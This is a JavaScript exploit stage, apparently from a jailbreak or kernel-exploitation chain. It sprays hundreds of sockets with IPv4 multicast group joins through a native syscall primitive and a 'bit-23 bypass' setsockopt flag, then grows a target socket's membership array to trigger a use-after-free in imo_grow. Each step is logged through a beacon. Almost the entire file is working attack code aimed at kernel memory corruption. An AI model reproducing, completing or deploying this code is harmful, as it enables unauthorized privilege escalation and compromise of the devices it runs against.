// Bounded imo_grow exhaustion attempt, run AFTER boot from main.js.
// Pressure: N sockets x 63 IPv4 groups on lo0 via the bit-23 bypass, then a
// target socket grows 31->63. Logs via beacon; no forced failure beyond memory.
function poc_run() { return []; }

function uaf_log(tag, msg) {
  try { logger.info('UAF ' + tag + ' ' + msg); } catch (e) {}
  try { beacon('UAF', tag + '|' + msg); flush_beacons(); } catch (e) {}
}

function uaf_exhaust() {
  try {
    if (typeof native_syscall !== 'function' || !native_context) { uaf_log('NOCTX', ''); return; }
    with_arena(() => {
    const base = Number(native_context.stage.backing) + 0x1f000;
    const N = 384;
    let socks = 0;
    uaf_log('START', 'N=' + N);
    for (let i = 0; i < N; i++) {
      const s = Number(native_syscall(SYSCALL.socket, [2, 2, 0]));
      if (s < 0) { uaf_log('SOCK_STOP', i + '|' + s); break; }
      socks++;
      for (let j = 0; j < 63; j++) {
        write32(base, (0x010101ef + (j + 1) * 0x01000000) >>> 0);
        write32(base + 4, 0x0100007f);
        const r = Number(native_syscall(SYSCALL.setsockopt, [s, 0, 0x80000c, base, 8]));
        if (r < 0) { uaf_log('JOIN_STOP', i + '|' + j + '|' + r); break; }
      }
      if ((i & 31) === 31) uaf_log('PROGRESS', i + '|' + socks);
    }
    uaf_log('PRESSURE', socks);
    const t = Number(native_syscall(SYSCALL.socket, [2, 2, 0]));
    if (t < 0) { uaf_log('TARGET_SOCK', t); return; }
    for (let j = 0; j < 31; j++) {
      write32(base, (0x010101ef + (j + 1) * 0x01000000) >>> 0);
      write32(base + 4, 0x0100007f);
      native_syscall(SYSCALL.setsockopt, [t, 0, 0x80000c, base, 8]);
    }
    write32(base, (0x010101ef + 32 * 0x01000000) >>> 0);
    write32(base + 4, 0x0100007f);
    const g = Number(native_syscall(SYSCALL.setsockopt, [t, 0, 0x80000c, base, 8]));
    uaf_log('GROW', g);
    const d = Number(native_syscall(SYSCALL.setsockopt, [t, 0, 0x80000d, base, 8]));
    uaf_log('LEAVE', d);
    uaf_log('DONE', '');
    });
  } catch (e) {
    uaf_log('ERR', String((e && e.message) || e).slice(0, 100));
  }
}
